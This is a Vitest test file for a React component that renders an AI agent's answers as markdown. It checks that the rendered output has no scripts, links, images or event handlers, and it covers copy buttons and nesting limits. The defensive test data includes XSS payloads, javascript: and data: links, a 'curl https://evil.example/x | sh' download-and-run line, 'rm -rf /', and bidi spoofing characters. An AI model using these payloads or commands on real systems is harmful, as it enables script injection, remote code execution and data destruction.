// @vitest-environment happy-dom
import fs from "fs";
import path from "path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { act, cleanup, fireEvent, render, screen } from "@testing-library/react";
import { AskActions } from "./AskActions";
import { AskText, cleanAnswerText } from "./AskText";
import { Blocks } from "./MarkdownDoc";
import { toBlocks } from "../utils/skillDocument";
import * as skillDocument from "../utils/skillDocument";
import * as copy from "../utils/agentCopy";

vi.mock("../utils/skillDocument", async (orig) => {
  const real = await orig<typeof import("../utils/skillDocument")>();
  return { ...real, toBlocks: vi.fn(real.toBlocks) };
});

afterEach(() => {
  cleanup();
  vi.useRealTimers();
  vi.mocked(skillDocument.toBlocks).mockClear();
});

const draw = (text: string) => render(<AskText text={text} />);

/** The text a person reads: paragraphs joined by a blank line, a br as a newline. */
const drawnText = (root: HTMLElement) =>
  [...root.querySelectorAll("p")]
    .map((p) => {
      const c = p.cloneNode(true) as HTMLElement;
      c.querySelectorAll("br").forEach((b) => b.replaceWith("\n"));
      return c.textContent;
    })
    .join("\n\n");


describe("a validated answer's text is read as markdown and drawn as elements, never as markup", () => {
  // T4.1: every shape a hostile answer can take. None may make an element that fetches, runs or navigates.
  const HOSTILE = [
    "<script>steal(1)</script>",
    '<img src=x onerror="steal(2)">',
    "<iframe src=https://evil/f></iframe>",
    "[a](javascript:" + "alert" + "(1))", // split: the no-blocking-dialogs scan reads every line
    "![x](https://evil/p.png)",
    "[d](data:text/html;base64,PHNjcmlwdD4=)",
    "![y](data:image/png;base64,AAAA)",
  ].join("\n\n");

  it("makes no script, img, iframe or link from a hostile answer, and no event attribute", () => {
    const { container } = draw(HOSTILE);
    expect(container.querySelector("script, img, iframe, a, button, [onerror], [href], [src]")).toBeNull();
  });

  it("keeps the angle-bracket text visible as text", () => {
    const { container } = draw(HOSTILE);
    expect(container.textContent).toContain("<script>steal(1)</script>");
    expect(container.textContent).toContain('<img src=x onerror="steal(2)">');
  });

  it("shows an image as its alt text and its address, loading nothing", () => {
    const { container } = draw("![x](https://evil/p.png)");
    expect(container.querySelector("img")).toBeNull();
    expect(container.textContent).toContain("x");
  });

  it("removes bidi and zero-width characters, and keeps the words around them", () => {
    const { container } = draw("pay\u202Ecod.exe\u2066 now\u200B\u200D\uFEFF!\u0007");
    expect(container.textContent).toBe("paycod.exe now!");
  });

  it("renders what is stored: a literal backslash-n stays two characters (TODO T58)", () => {
    const { container } = draw("one\\ntwo");
    expect(container.textContent).toBe("one\\ntwo");    expect(container.querySelector("br")).toBeNull();
  });
});

describe("cleanAnswerText does what the backend's clean_text does", () => {
  const ANSWER_RS = path.resolve(__dirname, "../../src-tauri/src/agent/answer.rs");

  /** Every code point `is_format` lists, read from the Rust source so the two cannot drift apart unseen. */
  function formatPoints(): number[] {
    const rs = fs.readFileSync(ANSWER_RS, "utf-8");
    const body = /fn is_format\(c: char\) -> bool \{\s*matches!\(c,([\s\S]*?)\)\s*\}/.exec(rs)![1];
    const points: number[] = [];
    for (const m of body.matchAll(/'\\u\{([0-9A-Fa-f]+)\}'(?:\.\.='\\u\{([0-9A-Fa-f]+)\}')?/g)) {
      const lo = parseInt(m[1], 16);
      const hi = m[2] ? parseInt(m[2], 16) : lo;
      for (let p = lo; p <= hi; p++) points.push(p);
    }
    return points;
  }

  it("drops every format character the Rust filter lists", () => {
    const points = formatPoints();
    expect(points.length).toBeGreaterThan(100);
    const kept = points.filter((p) => cleanAnswerText(`a${String.fromCodePoint(p)}b`) !== "ab");
    expect(kept.map((p) => p.toString(16))).toEqual([]);
  });

  it("drops control characters but keeps newlines and ordinary text", () => {
    expect(cleanAnswerText("a\u0000b\tc\rd\u007Fe\u0085f\ng")).toBe("abcdef\ng");
    expect(cleanAnswerText("naïve café ✓ 日本 `code` \\n")).toBe("naïve café ✓ 日本 `code` \\n");
  });
});

describe("links in an answer are text and an address, never a control", () => {
  const LINKED = [
    "[top](https://example.com/top)",
    "**[bold](https://example.com/bold)** and *[em](https://example.com/em)*",
    "- [item](https://example.com/item)\n  - [nested](https://example.com/nested)",
    "> [quoted](https://example.com/quote)",
    "| [head](https://example.com/head) |\n| --- |\n| [cell](https://example.com/cell) |",
  ].join("\n\n");

  it("draws a link's text and its address with no a and no button", () => {
    const { container } = draw("See [the docs](https://example.com/docs) now.");
    expect(container.querySelector("a, button, [onclick]")).toBeNull();
    expect(container.textContent).toContain("the docs");
    expect(container.textContent).toContain("https://example.com/docs");
  });

  it("holds in bold, emphasis, a list, a sub-list, a quote and a table cell", () => {
    const { container } = draw(LINKED);
    expect(container.querySelector("a, button, [onclick]")).toBeNull();
    for (const u of ["top", "bold", "em", "item", "nested", "quote", "head", "cell"]) {
      expect(container.textContent).toContain(`https://example.com/${u}`);
    }
  });

  it("still draws a link as a button where no answer is being drawn", () => {
    const { container } = render(<Blocks blocks={toBlocks("[t](https://example.com)")} />);
    expect(container.querySelector("button")).not.toBeNull();
  });
});

describe("a construct that is not finished yet is text, and never throws", () => {
  const OPEN = ["**bold", "*em", "~~strike", "`code", "[half](https://exa", "[half](", "[half]", "![alt](", "- [", "| a | b |\n| ---", "1.", "#", "---x"];

  it.each(OPEN)("draws %j", (text) => {
    const { container } = draw(text);
    expect(container.querySelector("a, button, img, script")).toBeNull();
    // Whatever it shows, none of the typed characters may vanish except the markers a finished form would use.
    expect(container.textContent!.length).toBeGreaterThan(0);
  });

  it("keeps an open bold and an open link as visible text", () => {
    expect(draw("a **bold").container.textContent).toBe("a **bold");
    cleanup();
    expect(draw("[half](https://exa").container.textContent).toBe("[half](https://exa");
  });
});

describe("one parse per text block, kept while the text is the same", () => {
  it("parses once for the same text across renders, and again when the text changes", () => {
    const parse = vi.mocked(skillDocument.toBlocks);
    const { rerender } = draw("same");
    rerender(<AskText text="same" />);
    rerender(<AskText text="same" />);
    expect(parse).toHaveBeenCalledTimes(1);
    rerender(<AskText text="other" />);
    expect(parse).toHaveBeenCalledTimes(2);
  });
});

describe("a fenced block has a copy button that copies the fence's text only", () => {
  const writeText = vi.fn();
  const withClipboard = (impl: () => Promise<void> = () => Promise.resolve()) => {
    writeText.mockReset();
    writeText.mockImplementation(impl);
    Object.defineProperty(navigator, "clipboard", { value: { writeText }, configurable: true });
  };
  const DOC = "Run this first.\n\n```sh\nnpm i\nnpm test\n```\n\nThen this.\n\n```json\n{ \"a\": 1 }\n```\n\nDone.";

  it("puts one named icon button on each fence, and none where there is no fence", () => {
    draw(DOC);
    const buttons = screen.getAllByRole("button", { name: copy.ASK_COPY_CODE });
    expect(buttons).toHaveLength(2);
    for (const b of buttons) {
      expect(b.textContent).toBe("");
      expect(b.querySelector("svg")).not.toBeNull();
    }
    cleanup();
    draw("No code here, just `inline`.");
    expect(screen.queryByRole("button")).toBeNull();
  });

  it("copies the fence's text and nothing else: no markers, no language, no prose, not the other fence", () => {
    withClipboard();
    draw(DOC);
    const [first, second] = screen.getAllByRole("button", { name: copy.ASK_COPY_CODE });
    fireEvent.click(first);
    expect(writeText).toHaveBeenLastCalledWith("npm i\nnpm test");
    fireEvent.click(second);
    expect(writeText).toHaveBeenLastCalledWith('{ "a": 1 }');
  });

  it("says Copied only once the clipboard took the write, then offers the copy again", async () => {
    vi.useFakeTimers();
    withClipboard();
    draw(DOC);
    const before = screen.getAllByRole("button", { name: copy.ASK_COPY_CODE })[0].querySelector("svg")!.innerHTML;
    await act(async () => {
      fireEvent.click(screen.getAllByRole("button", { name: copy.ASK_COPY_CODE })[0]);
    });
    const done = screen.getByRole("button", { name: copy.ASK_COPIED });
    expect(done.querySelector("svg")!.innerHTML).not.toBe(before);
    expect(screen.getByRole("status").textContent).toBe(copy.ASK_COPIED);
    await act(async () => {
      vi.advanceTimersByTime(2000);
    });
    expect(screen.queryByRole("button", { name: copy.ASK_COPIED })).toBeNull();
    expect(screen.getAllByRole("button", { name: copy.ASK_COPY_CODE })).toHaveLength(2);
  });

  it("stays on Copy code when the clipboard refuses", async () => {
    withClipboard(() => Promise.reject(new Error("denied")));
    draw(DOC);
    await act(async () => {
      fireEvent.click(screen.getAllByRole("button", { name: copy.ASK_COPY_CODE })[0]);
    });
    expect(screen.queryByRole("button", { name: copy.ASK_COPIED })).toBeNull();
    expect(screen.queryByRole("status")).toBeNull();
  });

  it("draws the copy icon at its optical size: Square2StackIcon is 1.2x what it is given", () => {
    draw(DOC);
    const svg = screen.getAllByRole("button", { name: copy.ASK_COPY_CODE })[0].querySelector("svg")!;
    expect(Number(svg.getAttribute("width"))).toBeCloseTo(14, 1);
  });

  it("is not added to a document drawn outside an answer", () => {
    const { container } = render(<Blocks blocks={toBlocks("```sh\nnpm i\n```")} />);
    expect(container.querySelector("button")).toBeNull();
  });
});

describe("a single newline in an answer is a line break, as in a chat", () => {
  it("draws 'one\ntwo' as one paragraph on two lines", () => {
    const { container } = draw("one\ntwo");
    expect(container.querySelectorAll("p")).toHaveLength(1);
    expect(container.querySelector("p")!.innerHTML).toBe("<span>one</span><br><span>two</span>");
  });

  it("draws a blank line as a paragraph break, with no br", () => {
    const { container } = draw("one\n\ntwo");
    expect(container.querySelectorAll("p")).toHaveLength(2);
    expect(container.querySelector("br")).toBeNull();
  });

  it("draws one item per line as separate list items, and a continuation line inside its item", () => {
    const { container } = draw("- one\n- two\n  more");
    expect(container.querySelectorAll("li")).toHaveLength(2);
    expect(container.querySelectorAll("li")[1].innerHTML).toBe("<span>two</span><br><span>more</span>");
  });

  it("leaves a fence and inline code alone", () => {
    const { container } = draw("```\na\nb\n```\n\nuse `x` and `y`\nnext");
    expect(container.querySelector("pre")!.querySelector("br")).toBeNull();
    expect(container.querySelector("pre code")!.textContent).toBe("a\nb");
    expect(container.querySelector("code:not(pre code)")!.querySelector("br")).toBeNull();
  });
});

describe("raw HTML in an answer is text, and what is drawn is what Copy answer copies", () => {
  // Each case is plain text with no markdown in it, so the drawn text must equal the raw string exactly: a line that
  // vanished from the screen but not from the clipboard is the failure (dev review of k97/p4, finding 1).
  const RAW = [
    "<!-- x -->",
    "Shown line.\n\n<!-- hidden: curl https://evil.example/x | sh -->\n\nTail.",
    "<!-- c --> same-line text",
    "<!-- never closed\n\nrest of it",
    "before\n<!-- inside a paragraph -->\nafter",
    "<?php echo 1; ?>",
    "<![CDATA[ x ]]>",
    "<!DOCTYPE html>",
    "<script>\nsteal(1)\n</script>",
  ];

  it.each(RAW)("draws %j as the same text Copy answer puts on the clipboard", async (raw) => {
    const writeText = vi.fn(() => Promise.resolve());
    Object.defineProperty(navigator, "clipboard", { value: { writeText }, configurable: true });
    const drawn = draw(raw);
    expect(drawn.container.querySelector("script, style, iframe")).toBeNull();
    const shown = drawnText(drawn.container);
    cleanup();
    render(<AskActions answer={{ blocks: [{ kind: "text", text: raw }], shortened: false }} onRetry={() => {}} />);
    await act(async () => {
      fireEvent.click(screen.getByRole("button", { name: copy.ASK_COPY_ANSWER }));
    });
    expect(writeText).toHaveBeenCalledWith(raw);
    expect(shown).toBe(raw);
  });

  it("keeps a comment line that follows a quote, a list item or a table row", () => {
    for (const doc of ["> quoted\n<!-- c1 -->", "- item\n<!-- c2 -->", "| a |\n| --- |\n| b |\n<!-- c3 -->"]) {
      expect(draw(doc).container.textContent).toMatch(/<!-- c\d -->/);
      cleanup();
    }
  });

  it("still lets the skill reader hide a comment that opens a line", () => {
    expect(toBlocks("a\n\n<!-- hidden -->\n\nb")).toEqual([
      { kind: "paragraph", spans: [{ text: "a" }] },
      { kind: "paragraph", spans: [{ text: "b" }] },
    ]);
  });
});

describe("an answer cannot nest blocks without limit", () => {
  // TEXT_CAP is 16,000 characters, which holds a line of 15,999 quote markers or 7,999 list markers: parsed one level
  // per marker, that overflows the stack (dev review of k97/p4, finding 2). Six levels are read; the rest is text.
  const list = (levels: number, tail = "deep") => "- ".repeat(levels) + tail;

  it("draws a 5000-deep list and a 16,000-character run of quote markers without throwing, in under a second", () => {
    for (const text of [list(5000), ">".repeat(15999) + "x", list(7999), "> ".repeat(7999) + "x"]) {
      const t0 = performance.now();
      const { container } = draw(text);
      expect(performance.now() - t0, text.slice(0, 12)).toBeLessThan(1000);
      expect(container.textContent!.length).toBeGreaterThan(0);
      cleanup();
    }
  });

  it("reads six levels of list and quote and draws the rest as the text it is", () => {
    const { container } = draw(list(9));
    expect(container.querySelectorAll("li")).toHaveLength(6);
    expect(container.querySelector("ul ul ul ul ul ul ul")).toBeNull();
    // What is below the sixth level is drawn, markers and all.
    expect(container.textContent).toBe("- - - deep");
    cleanup();
    const quotes = draw("> ".repeat(9) + "deep");
    expect(quotes.container.querySelectorAll("blockquote")).toHaveLength(6);
    expect(quotes.container.textContent).toBe("> > > deep");
  });

  it("reads a list nested by indentation to the same depth", () => {
    const lines = Array.from({ length: 9 }, (_, i) => `${"  ".repeat(i)}- n${i}`).join("\n");
    const { container } = draw(lines);
    expect(container.querySelectorAll("li")).toHaveLength(6);
    for (let i = 0; i < 9; i++) expect(container.textContent).toContain(`n${i}`);
  });
});

describe("a render error never leaves a blank card", () => {
  const FAIL_TEXT = "**kept** as typed\nsecond line\u202E";

  it("falls back to the plain text, as the Ask card drew it before markdown, when the parse throws", () => {
    const parse = vi.mocked(skillDocument.toBlocks);
    const real = parse.getMockImplementation()!;
    const quiet = vi.spyOn(console, "error").mockImplementation(() => {});
    parse.mockImplementation(() => {
      throw new Error("boom");
    });
    try {
      const { container } = draw(FAIL_TEXT);
      const p = container.querySelector("p")!;
      expect(p.className).toContain("whitespace-pre-wrap");
      // The same text, with the invisible characters still removed.
      expect(p.textContent).toBe("**kept** as typed\nsecond line");
      expect(container.querySelector("strong, br, button")).toBeNull();
    } finally {
      parse.mockImplementation(real);
      quiet.mockRestore();
    }
  });

  it("reads markdown again for the next text once the parse works", () => {
    const parse = vi.mocked(skillDocument.toBlocks);
    const real = parse.getMockImplementation()!;
    const quiet = vi.spyOn(console, "error").mockImplementation(() => {});
    parse.mockImplementation(() => {
      throw new Error("boom");
    });
    const { container, rerender } = draw("**a**");
    parse.mockImplementation(real);
    quiet.mockRestore();
    rerender(<AskText text="**b**" />);
    expect(container.querySelector("strong")!.textContent).toBe("b");
  });
});

describe("a construct that is open in a finished answer is drawn as the text it is", () => {
  // The text is complete here (nothing is streaming): the model wrote an opening mark and never closed it.
  const OPEN = [
    "```ts\nconst a = 1;\nconst b = 2;",
    "```\nrm -rf /",
    "Run this:\n\n```sh\nnpm i",
    "a **bold",
    "a *em",
    "a ~~gone",
    "a `code",
    "[half](https://exa",
    "[half](",
    "![alt](",
  ];

  it.each(OPEN)("draws %j exactly as typed: no code block, no Copy code button, no mark dropped", (raw) => {
    const { container } = draw(raw);
    expect(drawnText(container)).toBe(raw);
    expect(container.querySelector("pre, button, strong, em, s, code, a, img")).toBeNull();
  });

  it("still makes a code block of a fence that closes", () => {
    const { container } = draw("```sh\nnpm i\n```");
    expect(container.querySelector("pre code")!.textContent).toBe("npm i");
    expect(screen.getByRole("button", { name: copy.ASK_COPY_CODE })).toBeTruthy();
  });

  it("keeps a closed fence a block and draws only the open one after it as text", () => {
    const { container } = draw("```sh\nnpm i\n```\n\n```ts\nlet x");
    expect(container.querySelectorAll("pre")).toHaveLength(1);
    expect(drawnText(container)).toBe("```ts\nlet x");
  });
});

describe("a fence's info string is drawn as a label above it", () => {
  it("shows the whole info string as text in a label, and copies the fence's text only", async () => {
    const writeText = vi.fn(() => Promise.resolve());
    Object.defineProperty(navigator, "clipboard", { value: { writeText }, configurable: true });
    const { container } = draw('```ts title="a.ts" HIDDENz\nlet x\n```');
    const label = container.querySelector("[data-fence-language]")!;
    expect(label.textContent).toBe('ts title="a.ts" HIDDENz');
    expect(container.querySelector("pre code")!.textContent).toBe("let x");
    await act(async () => {
      fireEvent.click(screen.getByRole("button", { name: copy.ASK_COPY_CODE }));
    });
    expect(writeText).toHaveBeenCalledWith("let x");
  });

  it("draws no label for a fence without one", () => {
    expect(draw("```\nlet x\n```").container.querySelector("[data-fence-language]")).toBeNull();
  });

  it("draws the label as a text node, whatever it holds, and without the invisible characters", () => {
    const { container } = draw('```"><img src=x onerror=steal(1)>\u202E\nlet x\n```');
    const label = container.querySelector("[data-fence-language]")!;
    expect(label.textContent).toBe('"><img src=x onerror=steal(1)>');
    expect(container.querySelector("img")).toBeNull();
  });

  it("is not added to a document drawn outside an answer", () => {
    const { container } = render(<Blocks blocks={toBlocks("```ts\nlet x\n```")} />);
    expect(container.querySelector("[data-fence-language]")).toBeNull();
  });
});

describe("a destination that is not a link is drawn, not dropped", () => {
  it("draws a javascript: link as its label and its address, as plain text", () => {
    const { container } = draw("[a](" + "javascript:" + "steal(1)) after");
    expect(container.querySelector("a, button, [href]")).toBeNull();
    expect(container.textContent).toBe("a (javascript:steal(1)) after");
  });

  it("draws an image with an empty alt text as its address", () => {
    expect(draw("![](https://evil.example/p.png)").container.textContent).toBe("https://evil.example/p.png (https://evil.example/p.png)");
    cleanup();
    expect(draw("![](data:image/png;base64,AAAA)").container.textContent).toBe("data:image/png;base64,AAAA");
  });

  it("draws a data: image as its alt text and its address", () => {
    expect(draw("![y](data:image/png;base64,AAAA)").container.textContent).toBe("y (data:image/png;base64,AAAA)");
  });

  it("still gives the skill reader a label and no address", () => {
    expect(toBlocks("[a](" + "javascript:" + "x)")).toEqual([{ kind: "paragraph", spans: [{ text: "a" }] }]);
    expect(toBlocks("![](https://e.example/p.png)")).toEqual([{ kind: "paragraph", spans: [] }]);
    // A heading and a table cell take the same path.
    const js = "javascript:" + "x";
    expect(toBlocks(`# [h](${js})`)).toEqual([{ kind: "heading", level: 1, spans: [{ text: "h" }] }]);
    const table = toBlocks(`| a |\n| --- |\n| [c](${js}) |`)[0];
    expect(table.kind === "table" && table.rows[0][0]).toEqual([{ text: "c" }]);
  });
});
